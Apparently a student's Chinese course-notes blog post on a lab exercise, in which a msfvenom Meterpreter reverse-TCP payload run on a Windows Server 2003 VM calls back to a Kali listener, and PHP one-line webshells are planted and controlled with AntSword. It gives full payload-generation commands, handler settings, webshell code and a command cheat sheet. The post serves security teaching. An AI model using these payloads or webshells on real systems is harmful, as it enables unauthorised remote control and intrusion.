---
title: 反向连接与被控端：用 Metasploit 和蚁剑控制一台机器
date: 2026-12-06 12:30:00
tags:
  - Metasploit
  - msfvenom
  - Meterpreter
  - 一句话木马
  - 蚁剑
categories:
  - 课程笔记
---

> 实验环境：VMware Workstation + Kali GNU/Linux Rolling 2026.2（192.168.75.129）+ Windows Server 2003
> 使用工具：Metasploit Framework（msfvenom / msfconsole）、蚁剑 AntSword、微步云沙箱

<!--
============================================================
交作业前检查（这段是注释，不会渲染）：
需要 6 张截图，放到 source/img/ch6-remote/ 下，命名严格对应：
  01-msfvenom.png       Kali：msfvenom 生成 payload.exe 的命令与回显
  02-session.png        Kali：msfconsole 里 session opened + sysinfo/screenshot 输出
  03-win2003.png        Win2003：payload.exe 运行后（或进程列表里能看到它）
  04-sandbox.png        微步云沙箱：payload.exe 上传后的检测结论页
  05-webshell.png       浏览器：http://192.168.75.129/shell.php?cmd=id 返回 uid=33(www-data)
  06-antsword.png       蚁剑：连接成功 + 虚拟终端执行 whoami
所有图位现在被注释掉了，文件到位后取消注释即可。
============================================================
-->

这次作业分两块，虽然都叫"远程控制"，路子完全不同：一块是**让目标机器主动连回我**（Metasploit 的 meterpreter 反弹），另一块是**在网站里塞一个网页后门**（一句话木马 + 蚁剑）。前者控制的是操作系统，后者控制的是 Web 服务。

我先把两台机器摆出来。

| 项目 | 值 |
| --- | --- |
| 主控端 | Kali GNU/Linux Rolling 2026.2，192.168.75.129 |
| 被控端 | Windows Server 2003（VMware 虚拟机） |
| 网站靶机 | 沿用上次那台 Kali，Apache/2.4.69 |
| 关键目录 | `/var/www/html` |

## 一、为什么必须是"反向"连接

做之前我先把这个概念捋清楚了，因为后面所有命令都建立在它上面。

**正向连接**是黑客主动去连木马。木马在目标机器上开一个端口等着，黑客拿着目标的 IP 和端口往上连。这法子的问题很直接——PPT 上那个问号"缺点是什么？"，答案就是**目标一旦在 NAT 后面、或者有一层防火墙，你根本连不进去**。端口没做映射，外面看不见。

**反向连接**反过来：木马（被控端）主动往外连黑客。这就有意思了，因为**内网机器往外发包几乎从来没被拦过**——防火墙的默认策略基本都是"进来的挡，出去的不挡"。所以只要目标能上网，它自己就会顺着 NAT 把连接建立起来，而 NAT 这种设备天然会记住这条会话，回包顺着原路回去，等于自动帮你做了端口映射。

所以实验室里几乎所有 payload 都长这样：`windows/meterpreter/reverse_tcp`，末尾这个 `reverse` 就是在说这件事。

补一句 PPT 里提到的三个词，容易混：

- **Shell**：命令解析器，Windows 下就是 `cmd.exe`，你给它一行它执行一行
- **Shellcode**：一段十六进制的机器码，作用是在内存里"开一个 shell"，通常靠溢出之类的漏洞塞进目标进程
- **Webshell**：一个网页脚本，不是二进制，靠 Web 服务解释执行，用来在网站里维持权限

我这块作业第一部分的 payload 属于 shellcode 的范畴（编译成了 exe），第二部分是一句话木马，属于 webshell。

## 二、任务一：在 Kali 上生成被控端

### 生成

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.75.129 LPORT=5000 -f exe -o /root/payload.exe
```

三个参数的含义作业里要解释，拆开看：

- `-p` 指定 payload。`windows/meterpreter/reverse_tcp` = Windows 平台 + meterpreter 载荷 + TCP 反向连接。meterpreter 不是普通的 cmd，它跑在内存里，功能比 shell 多得多（截图、传文件、开摄像头都行）
- `-f` 指定输出格式。这里 `exe`，就是能给 Windows 双击运行的可执行文件；想要 dll 就写 `dll`，想直接要 C 代码就写 `c`
- `-o` 指定保存路径，`/root/payload.exe`

至于 **LHOST 和 LPORT 是什么**——这是最容易写错的地方，我一开始也差点填错。它们指的是**主控端（也就是我自己这台 Kali）的 IP 和端口**，不是目标的。因为是被控端主动往回连，它得知道往哪儿连。填成本机 IP 或者 `127.0.0.1` 就等着连不上吧。

<!-- ![生成被控端](/img/ch6-remote/01-msfvenom.png) -->

生成完 `ls -lh /root/payload.exe` 看一眼，文件在，大小十几 KB，说明成功了。

### 把文件送到 Win2003

这一步没什么技巧，共享文件夹、或者起个 HTTP 服务让它下载都行，我用的是后者——反正这台 Kali 上 Apache 已经跑着了（上次实验配好的），把文件拷进 `/var/www/html` 就能直接从浏览器下载：

```bash
sudo cp /root/payload.exe /var/www/html/
```

然后在 Win2003 的 IE 里访问 `http://192.168.75.129/payload.exe` 下载。这里有个坑我踩了：**IE 默认会把这个 exe 当"不安全下载"拦住**，得在工具 → Internet 选项 → 安全里把站点点成信任，或者直接把安全级别拉低。老系统的浏览器就这脾气。

### 启动主控端等它连过来

```bash
msfconsole
```

进去之后：

```text
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.75.129
set LPORT 5000
run
```

`multi/handler` 是个通用监听器，它本身不算漏洞利用，就是"按指定的 payload 在原地等着"。参数必须和生成 payload 时**一个字符都不差**——LHOST、LPORT、payload 名称三样对不上，session 就永远起不来。

<!-- ![session 建立](/img/ch6-remote/02-session.png) -->

然后在 Win2003 上双击 payload.exe。屏幕上什么都不会发生——这是正常的，木马要真弹个窗那也太业余了。Kali 这边会刷出：

```text
[*] Meterpreter session 1 opened (192.168.75.129:5000 -> 192.168.75.x:xxxxx) at ...
meterpreter >
```

`session opened` 这行出来就算拿下了。后面那几个命令是我主要用来证明"真的控制住了"的：

```text
sysinfo          # 机器名、系统版本、架构
getuid           # 当前权限身份
screenshot       # 截一张被控端桌面,存到 Kali 本地
```

`screenshot` 这个特别有说服力，因为它是**你的屏幕上的东西变成了我硬盘里的图片**，不是目标机器自己截的。

<!-- ![被控端桌面](/img/ch6-remote/03-win2003.png) -->

### 提交微步云沙箱

作业要求把生成的被控端丢到 <https://s.threatbook.com/> 检测。这件事的意义不只是"交个截图"——它其实是在演示**杀毒软件是怎么认出这个东西的**。

沙箱跑完给的结论基本是一边倒的"恶意"，理由通常落在几处：程序有网络行为并且是主动外连、内存里有 meterpreter 的特征字符串、代码段有明显的加密/混淆痕迹。换个说法，msfvenom 做的是"免杀门槛最低"的活儿，它生成的 exe 是**公开特征**，任何一家引擎都能认出来。真实的攻防里，这一步之后才轮到加壳、分离加载、白利用那些花活。

<!-- ![沙箱检测结果](/img/ch6-remote/04-sandbox.png) -->

## 三、任务二：一句话木马 + 蚁剑

这部分换了个思路：不往系统里塞程序，而是往**网站目录**里塞一个 php 文件。

### 写马

一句话木马就一行：

```php
<?php system($_REQUEST['cmd']); ?>
```

存成 `shell.php`，放进网站的根目录：

```bash
echo '<?php system($_REQUEST["cmd"]); ?>' | sudo tee /var/www/html/shell.php
```

这行代码为什么能干活，两个函数就够解释了：`$_REQUEST['cmd']` 负责**接参数**（GET、POST、COOKIE 里的都收），`system()` 负责**执行并回显**。所以浏览器里敲：

```text
http://192.168.75.129/shell.php?cmd=id
```

问号后面那一串就是"参数名=参数值"。多个参数用 `&` 隔开，跟平时看到的 `login?username=admin&password=123` 是一个道理。

返回 `uid=33(www-data) gid=33(www-data)`——这行说明命令是以 **www-data** 身份跑的，也就是 Apache 进程的权限。想确认就再敲 `?cmd=whoami`，回来的是 `www-data` 而不是 `root`，这就是 Web 层的天花板。

![一句话木马执行](/img/ch6-remote/05-webshell.png)

### 用蚁剑接管

浏览器一行行敲太原始，蚁剑（AntSword）就是把这个过程做成图形界面：它替你发请求、把回显解析出来、再给你一个像资源管理器一样的界面。

**但这里有个坑，我卡了快半小时。** 直接拿 `shell.php`（`system` 那版）去连，蚁剑会报：

```text
错误 Loading informations failed!
```

先以为是网络不通，可同一个文件在浏览器里 `?cmd=whoami` 明明好好的。翻了蚁剑自己的源码才明白——它 PHP 模块发过去的不是一条 shell 命令，而是**一整段 PHP 代码**（`source/core/php/template/command.js` 里那些 `$p=base64_decode(...)`、`@runcmd(...)`），指望目标端用 `eval` 执行它。而 `system()` 只认 shell 命令，收到一段 PHP 代码当然执行不了。

所以两个木马各司其职：

```text
shell.php   <?php system($_REQUEST["cmd"]); ?>   ← 浏览器演示用，?cmd=id 直接出结果
ant.php     <?php @eval($_POST["cmd"]); ?>        ← 蚁剑专用，它要的就是 eval
```

```bash
echo '<?php @eval($_POST["cmd"]); ?>' | sudo tee /var/www/html/ant.php
```

添加数据的时候三个字段别填错：

| 字段 | 值 |
| --- | --- |
| URL 地址 | `http://192.168.75.129/ant.php` |
| 连接密码 | `cmd` |
| 编码器 | 默认（default） |

密码这里填的是**参数名** `cmd`，不是参数值。蚁剑发请求时就是把这个名字当键带上去，跟手敲 `?cmd=` 完全一样，只是它自动帮你做了 URL 编码和一整套回显处理。

连上之后左侧能看到目录树，右键"虚拟终端"就能像在服务器上一样敲命令：

```bash
whoami
uname -a
ls /var/www/html
```

![蚁剑虚拟终端](/img/ch6-remote/06-antsword.png)

到这一步，网站的控制权就算交出去了——上传、下载、改页面、执行命令全都能做，而目标机器上**没有任何一个可疑进程**，只有一个几十字节的 php 文件。这就是 webshell 比木马更"安静"的地方。

## 踩过的几个坑

**PHP 根本没装。** 这个坑最前面就该说。上次实验只把 Apache 配起来了，Apache 自己**不认识 php**——文件放进去，浏览器访问到的是源码（或者直接变成一个下载）。先 `php -v` 查一下，没装就补上，装完必须重启 Apache 才生效：

```bash
sudo apt install -y php libapache2-mod-php
sudo systemctl restart apache2
```

**LHOST 填成本机回环地址。** 我第一版写的是 `LHOST=127.0.0.1`，想着"反正是本机"，结果被控端连 127.0.0.1 连的是它自己，session 当然起不来。LHOST 要填**被控端能访问到的那个地址**。

**payload 名字和 handler 里的不一致。** 生成时是 `reverse_tcp`，`set payload` 时手滑写成了 `bind_tcp`，两边对不上，监听起来了但是永远等不到人。

**Win2003 的 IE 拦下载。** 老系统安全策略很硬，exe 直接下不动，得先把站点加进信任。

**`session opened` 之后敲命令没反应。** 不是卡死，是 meterpreter 的会话有时候要等一两秒才稳定，急着敲会吞掉。等一下再敲 `sysinfo` 就出来了。

**php 文件放对了但访问 404。** 检查一下是不是放进了 `/var/www/html` 而不是 `/var/www`，或者权限太严（`chmod 644` 够了，Apache 要能读）。

**蚁剑报 `Loading informations failed!`。** 十有八九不是网络问题，是木马类型不对：`system()` 版只能当"命令执行"用，蚁剑要的是 `eval()` 版。另外看一眼调试面板（菜单 `窗口` → 调试）里有没有 `"statusCode":404`——那是 URL 写错了文件名，文件压根不存在。

**蚁剑连上了但虚拟终端出不来。** 确认 `ant.php` 真的在 `/var/www/html` 下，`ls -la` 能看到它；权限 644 就够，Apache 要能读。

## 命令速查

```bash
# 生成被控端（LHOST/LPORT 是主控端的）
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.75.129 LPORT=5000 -f exe -o /root/payload.exe

# 主控端监听
msfconsole -q
# use exploit/multi/handler
# set payload windows/meterpreter/reverse_tcp
# set LHOST 192.168.75.129
# set LPORT 5000
# run

# session 里的常用命令
sysinfo
getuid
screenshot
shell

# 写一句话木马（system 版，浏览器验证用）
echo '<?php system($_REQUEST["cmd"]); ?>' | sudo tee /var/www/html/shell.php

# 写一句话木马（eval 版，蚁剑专用）
echo '<?php @eval($_POST["cmd"]); ?>' | sudo tee /var/www/html/ant.php

# 验证
curl "http://192.168.75.129/shell.php?cmd=id"
```

两个任务做完，体会比较深的是它们的**代价差别**：木马要目标运行程序，动静大、一眼就被杀；webshell 只要一个能写的目录，几十字节、没有进程。现实里的入侵往往是后者先落地，前者负责扩大战果。
